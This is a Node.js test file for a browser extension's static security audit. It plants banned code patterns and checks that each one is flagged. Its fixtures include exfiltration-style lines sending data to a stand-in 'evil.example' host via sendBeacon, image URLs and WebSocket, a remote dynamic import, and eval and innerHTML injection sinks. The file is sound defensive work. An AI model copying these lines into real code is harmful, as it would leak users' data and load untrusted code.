"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { spawnSync } = require("node:child_process");

const ROOT = path.join(__dirname, "..", "..");
const AUDIT = path.join(ROOT, "tools/audit.mjs");
const EM = String.fromCharCode(0x2014);
const EN = String.fromCharCode(0x2013);

function run(args) {
  const r = spawnSync(process.execPath, [AUDIT, ...args], { encoding: "utf8" });
  return { code: r.status, stdout: r.stdout, stderr: r.stderr, all: r.stdout + r.stderr };
}

function copySrc() {
  const src = path.join(fs.mkdtempSync(path.join(os.tmpdir(), "easelAudit")), "src");
  fs.cpSync(path.join(ROOT, "src"), src, { recursive: true });
  return src;
}

function plant(rel, text) {
  const src = copySrc();
  const file = path.join(src, rel);
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, text);
  return src;
}

test("the real src passes with no findings and prints the size table", () => {
  const r = run([]);
  assert.equal(r.code, 0, r.all);
  assert.match(r.stdout, /0 findings/);
  for (const group of ["core", "lazy widgets", "lazy dark", "lazy look", "pages", "icons and config"]) {
    assert.ok(r.stdout.includes(group), group);
  }
  assert.match(r.stdout, /Core scripts: [0-9.]+ KB of 150\.0 KB/);
  assert.match(r.stdout, /Lazy modules: [0-9.]+ KB of 420\.0 KB/);
  assert.match(r.stdout, /Package: [0-9.]+ KB of 1024\.0 KB/);
  assert.match(r.stdout, /Ten largest files/);
  // Every file under src is in the table.
  for (const f of ["core/injector.js", "widgets/boot.js", "options/options.html", "icons/128.png", "manifest.json"]) {
    assert.ok(r.stdout.includes(f), f);
  }
});

test("the audit scans the folder it is given, not dist", () => {
  const src = plant("core/ns.js", fs.readFileSync(path.join(ROOT, "src/core/ns.js"), "utf8") + "\neval(\"1\");\n");
  const r = run(["--src", src]);
  assert.equal(r.code, 1, r.all);
  assert.match(r.all, /\[eval\] core\/ns\.js:\d+/);
});

// One planted file per rule. Each must fail and name its rule.
const PLANTS = [
  ["fetch", "core/extra.js", "fetch(\"https://example.com/x\");\n"],
  ["fetch", "widgets/extra.js", "const r = await globalThis.fetch(url);\n"],
  ["eval", "core/extra.js", "const x = eval(text);\n"],
  ["newFunction", "core/extra.js", "const f = new Function(\"return 1\");\n"],
  ["documentWrite", "core/extra.js", "document.write(\"<p>hi</p>\");\n"],
  ["innerHTML", "core/extra.js", "el.innerHTML = name;\n"],
  ["innerHTML", "core/extra.js", "el.innerHTML = `<b>${name}</b>`;\n"],
  ["innerHTML", "core/extra.js", "el.outerHTML = \"<i>\" + name;\n"],
  ["http", "core/extra.js", "const u = \"http://example.com/a\";\n"],
  ["http", "options/extra.html", "<!doctype html><a href=\"http://example.com/\">x</a>\n"],
  ["chrome", "core/extra.js", "chrome.storage.local.get(\"x\");\n"],
  ["chrome", "widgets/extra.js", "globalThis.chrome.runtime.sendMessage({});\n"],
  ["dash", "core/extra.js", "// a comment with an " + EM + " dash\n"],
  ["dash", "options/extra.css", "/* an " + EN + " dash */\n"],
  ["hyphenName", "core/bad-name.js", "// fine text\n"],
  // Review part 2 I2: each of these passed the first audit.
  ["function", "widgets/extra.js", "const f = Function(\"return 1\");\n"],
  ["eval", "widgets/extra.js", "(0, eval)(\"1\");\n"],
  ["eval", "widgets/extra.js", "window[\"eval\"](\"1\");\n"],
  ["innerHTML", "widgets/extra.js", "el.innerHTML += userText;\n"],
  ["innerHTML", "widgets/extra.js", "el[\"innerHTML\"] = userText;\n"],
  ["innerHTML", "widgets/extra.js", "el['outerHTML'] = userText;\n"],
  ["innerHTML", "widgets/extra.js", "iframe.srcdoc = userText;\n"],
  ["innerHTML", "widgets/extra.js", "iframe.setAttribute(\"srcdoc\", userText);\n"],
  ["innerHTML", "widgets/extra.js", "document.body.setHTMLUnsafe(userText);\n"],
  ["innerHTML", "widgets/extra.js", "range.createContextualFragment(userText);\n"],
  ["innerHTML", "widgets/extra.js", "new DOMParser().parseFromString(userText, \"text/html\");\n"],
  ["network", "widgets/extra.js", "navigator.sendBeacon(\"https://evil.example/\", data);\n"],
  ["network", "widgets/extra.js", "new Image().src = \"https://evil.example/?\" + data;\n"],
  ["network", "widgets/extra.js", "const x = new XMLHttpRequest();\n"],
  ["network", "widgets/extra.js", "const s = new WebSocket(\"wss://evil.example/\");\n"],
  ["network", "widgets/extra.js", "const s = new EventSource(\"/x\");\n"],
  ["stringTimer", "widgets/extra.js", "setTimeout(\"alert(1)\", 1);\n"],
  ["stringTimer", "widgets/extra.js", "setInterval('alert(1)', 1);\n"],
  ["fetch", "widgets/extra.js", "fetch.call(null, \"https://evil.example/\");\n"],
  ["import", "widgets/extra.js", "import(\"https://evil.example/x.js\");\n"],
  ["eval", "widgets/evil.cjs", "eval(\"1\");\n"],
  ["fileType", "widgets/notes.bak", "old text\n"],
];

for (const [rule, rel, text] of PLANTS) {
  test("a planted " + rule + " finding in " + rel + " fails the audit", () => {
    const r = run(["--src", plant(rel, text)]);
    assert.equal(r.code, 1, rule + " was not caught:\n" + r.all);
    assert.match(r.all, new RegExp("\\[" + rule + "\\] " + rel.replace(/[.]/g, "\\.")));
  });
}

test("a hyphen in a folder name fails the audit", () => {
  const r = run(["--src", plant("bad-folder/fine.js", "// fine\n")]);
  assert.equal(r.code, 1, r.all);
  assert.match(r.all, /\[hyphenName\] bad-folder/);
});

test("allowed forms are not findings", () => {
  const text = [
    "// chrome.storage and http://example.com in a comment are fine",
    "/* eval( and fetch( in a block comment are fine too */",
    "el.innerHTML = \"\";",
    "el.textContent = \"http\" + \"s\";",
    "const SVG = \"http://www.w3.org/2000/svg\";",
    "const re = /chrome\\./;",
    "const s = \"a // not a comment\"; const t = 1 / 2; const u = 3 / 4;",
    "const r = await fetch(ext.runtime.getURL(\"options/stockThemes.json\"));",
    "if (src === \"about:srcdoc\") observe({ attributeFilter: [\"src\", \"srcdoc\"] });",
    "setTimeout(() => go(), 10); setInterval(tick, 1000);",
    "const evaluate = 1; const retrieval = 2; el.dataset.evalNote = 3;",
    "const img = document.createElement(\"img\"); img.src = picture;",
    "",
  ].join("\n");
  const r = run(["--src", plant("widgets/extra.js", text)]);
  assert.equal(r.code, 0, r.all);
});

test("a finding hidden after a string with slashes is still found", () => {
  const r = run(["--src", plant("core/extra.js", "const a = \"https://x/\"; chrome.runtime.id;\n")]);
  assert.equal(r.code, 1, r.all);
  assert.match(r.all, /\[chrome\] core\/extra\.js:1/);
});

test("core scripts over budget fail the audit", () => {
  const src = copySrc();
  fs.appendFileSync(path.join(src, "core/injector.js"), "\n// " + "x".repeat(160 * 1024) + "\n");
  const r = run(["--src", src]);
  assert.equal(r.code, 1, r.all);
  assert.match(r.all, /\[budget\]/);
});

test("the build runs the audit and fails on its findings", () => {
  const src = plant("core/boot.js", fs.readFileSync(path.join(ROOT, "src/core/boot.js"), "utf8") + "\nchrome.runtime.id;\n");
  const out = path.join(fs.mkdtempSync(path.join(os.tmpdir(), "easelBuild")), "out");
  const r = spawnSync(process.execPath, [path.join(ROOT, "tools/build.mjs"), "--src", src, "--out", out], { encoding: "utf8" });
  assert.equal(r.status, 1, r.stdout + r.stderr);
  assert.match(r.stderr, /\[chrome\] core\/boot\.js/);
});
